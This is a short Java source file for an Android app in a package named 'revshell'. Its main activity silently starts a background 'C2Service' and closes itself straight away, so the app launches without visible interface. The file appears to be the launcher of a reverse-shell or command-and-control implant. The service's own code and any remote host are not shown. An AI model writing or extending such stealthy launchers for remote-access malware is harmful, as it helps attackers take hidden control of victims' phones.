package com.revshell;

import android.app.Activity;
import android.content.Intent;
import android.os.Bundle;
import android.util.Log;

public class MainActivity extends Activity {
    private static final String TAG = "MainActivity";
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        Log.d(TAG, "MainActivity started, launching C2Service");
        
        // Start the C2 service
        Intent serviceIntent = new Intent(this, C2Service.class);
        startService(serviceIntent);
        
        // Finish the activity
        finish();
    }
}
